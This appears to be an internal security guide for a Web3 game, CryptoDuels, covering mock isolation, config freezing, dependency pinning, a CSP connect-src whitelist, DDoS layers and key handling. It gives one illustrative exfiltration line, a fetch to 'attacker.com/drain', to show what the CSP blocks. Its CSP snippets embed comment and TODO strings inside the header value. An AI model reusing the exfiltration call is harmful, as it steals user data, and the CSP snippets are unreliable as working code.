# Operational Defense — CryptoDuels

Layered, runtime/operational security for CryptoDuels. Loaded only when working
on supply chain, DDoS, OpSec, mock isolation, config freezing, or
`connect-src` whitelist. Does NOT cover CSP / WS / rate limit (those are in
the main `SKILL.md`).

---

## Mock Data Isolation

Mock files (fake balances, fixture duel results, test VRF seeds) **must never
execute in production**. Every mock file must call `assertMockMode()` at
**module scope** (not inside a function):

```ts
// packages/shared/src/testing/assert-mock-mode.ts
export const assertMockMode = (): void => {
  if (process.env.NODE_ENV === 'production') {
    throw new Error('Mock data loaded in production — critical security violation');
  }
};
```

**Where**: `__mocks__/*.ts`, `**/fixtures/*.ts`, `**/test-data/*.ts`, any file
exporting `MOCK_`/`FAKE_`/`STUB_` values.

**CI check**: grep mock files for `assertMockMode()` — fail build if missing.

**Anti-pattern**: `process.env.NODE_ENV !== 'production' ? await import('./mocks') : null`
— dynamic imports are NOT reliably tree-shaken. The module-scope guard is the
only reliable defense.

---

## Static Config Freezing

Game registries, tier configs, fee tables, contract addresses — use
`Object.freeze()` + `as const` at point of definition. Without freezing, a
player can mutate exported objects via browser console
(`FEE_TABLE.tier1.bps = 0`).

For nested objects, use a recursive `deepFreeze()` utility (`Object.freeze()`
is shallow).

| Config to freeze | Location |
|-----------------|----------|
| Game registry | `packages/shared/src/config/game-registry.ts` |
| Tier config | `packages/shared/src/config/tier-config.ts` |
| Fee tables | `packages/shared/src/config/fee-tables.ts` |
| Contract addresses | `packages/shared/src/config/addresses.ts` |
| WS message type enums | `packages/shared/src/ws/message-types.ts` |

---

## Supply Chain Defense

A compromised dependency can drain every connected wallet. The Ledger Connect
Kit hack (Dec 2023, ~$600K stolen) started with a compromised npm account that
published a version containing a wallet drainer. CryptoDuels handles real
money — supply chain is a critical attack surface.

### Pin Critical Web3 Dependencies

**Exact versions (no `^`) for any package that touches private keys, signatures,
or wallet connections:**

```jsonc
// package.json — these MUST be pinned
{
  "viem": "2.31.1",                       // NOT "^2.31.1"
  "wagmi": "2.15.4",                      // NOT "^2.15.4"
  "@sky-mavis/tanto-widget": "0.5.0"      // NOT "^0.5.0"
}
```

**Why**: A `^` range auto-installs patch/minor updates. If the package's npm
account is compromised, `pnpm install` on the next deploy silently pulls the
malicious version. Pinning forces explicit, reviewable upgrades.

**Other deps** (React, Tailwind, Zod, etc.) can use `^` — they don't handle
keys/signatures and are harder to weaponize.

### CI Audit Gate

```bash
pnpm audit --audit-level=high
```

If any dependency has a HIGH or CRITICAL advisory, the pipeline fails. This
catches known vulnerabilities before deploy — not zero-days, but covers the
common case.

### Real-Time Monitoring

- **Socket.dev GitHub App**: installs in 2 minutes, comments on PRs when a
  dependency introduces a known supply chain risk (typosquatting, install
  scripts, obfuscated code, maintainer takeover). Free for OSS, paid for
  private repos.
- Reviews new and updated deps automatically — catches what `pnpm audit`
  misses (audit only covers CVEs, not behavioral risks).

### Lockfile Policy

- `pnpm-lock.yaml` is **ALWAYS committed** — never in `.gitignore`
- The lockfile pins exact resolved versions for the entire dependency tree
- Without it, `pnpm install` resolves fresh versions → supply chain risk window
- CI should use `pnpm install --frozen-lockfile` to fail if lockfile is out
  of sync

### Suspicious Transitive Dependency Audit

When reviewing dependency changes (Dependabot PRs, manual upgrades):

```bash
pnpm why <package-name>
pnpm why crypto-browserify    # example: unexpected crypto package appeared
```

Look for: packages with install scripts (`preinstall`, `postinstall`),
packages with very few downloads, packages that changed maintainer recently,
packages with obfuscated code.

---

## connect-src Whitelist

The CSP `connect-src` directive controls which URLs the browser can
fetch/connect to. For a Web3 app that handles real money, this is the last
line of defense against injected drainer scripts that try to exfiltrate data
to attacker-controlled servers.

### Allowed Origins (Production)

```
connect-src 'self' wss://ws.cryptoduels.gg https://api-gateway.skymavis.com # error tracking provider — agregar solo si se adopta
```

| Origin | Purpose |
|--------|---------|
| `'self'` | Same-origin API calls, static assets |
| `wss://ws.cryptoduels.gg` | Worker WebSocket (matchmaking, game state) |
| `https://api-gateway.skymavis.com` | Ronin RPC via Sky Mavis gateway |
| `# error-tracking-csp-directive` | Solo si se adopta error tracking |

**Everything else is blocked.** If an XSS payload or compromised dependency
tries to `fetch('https://attacker.com/drain')`, the browser refuses the request.

### Implementation

In the CSP builder (`buildCsp` function in `proxy.ts`):

```ts
const connectSrc = [
  "'self'",
  process.env.NEXT_PUBLIC_WS_URL!,        // wss://ws.cryptoduels.gg
  'https://api-gateway.skymavis.com',     // Ronin RPC
  '// TODO: agregar dominio de error tracking si se adopta', // Solo si se adopta error tracking
].join(' ');
```

### Development Override

In dev, also allow `ws://localhost:*` and `http://localhost:*` for local
worker and HMR. Never allow `*` or `https:` (wildcard scheme) — defeats the
purpose entirely.

### When Adding New Services

If a new third-party service needs browser connectivity (analytics, feature
flags, etc.):
1. Add the exact origin to the CSP builder
2. Document why it's needed in this section
3. Prefer server-side proxying over direct browser→third-party connections

---

## DDoS Defense Stack

Gaming was the #1 targeted sector for DDoS in 2025 (94% YoY increase per
Cloudflare). CryptoDuels needs layered defense:

| Layer | Defense | Config |
|-------|---------|--------|
| **Edge** | Cloudflare Spectrum for WS protection (free tier covers 1 domain). Alternative: Cloudflare Proxy in front of Railway | Spectrum on `wss://ws.cryptoduels.gg` |
| **Connection** | Max 3 WS connections per IP, idle timeout 60s, max message size 4KB | Enforced in upgrade handler (see `ws-protocol` skill) |
| **Application** | Per-player rate limit (Redis sliding window — see SKILL.md) + per-IP rate limit (60 msg/min) | Per-IP uses same Redis sliding window, key: `rl:ip:{ip}:global` |
| **Infrastructure** | Railway auto-scaling, health checks trigger failover | `healthcheckPath: /health` in `railway.toml` |

Per-IP rate limiting is separate from per-player: an unauthenticated attacker
can flood connections before SIWE auth completes. The IP limit catches this.

---

## Operational Security (OpSec)

| Rule | Detail |
|------|--------|
| Key sharing | NEVER share operator private key via Slack/Discord/email |
| Key storage | Railway sealed environment variables (encrypted at rest, not visible in logs) |
| Deployer key | Hardware wallet (Ledger) for mainnet. Testnet can use hot wallet |
| npm supply chain | Verify packages before install: `pnpm why <package>`, check maintainer, check Socket.dev alerts |
| Account 2FA | Enable 2FA on GitHub, npm, Railway, Vercel — all accounts with deploy access |
| Admin operations | Multisig for admin operations post-MVP (see `gnosis-safe-multisig` skill) |

**Lesson from Munchables hack (2024)**: insider threat is real. A developer
with deploy access inserted a backdoor. Multisig ensures no single person can
execute admin operations unilaterally.
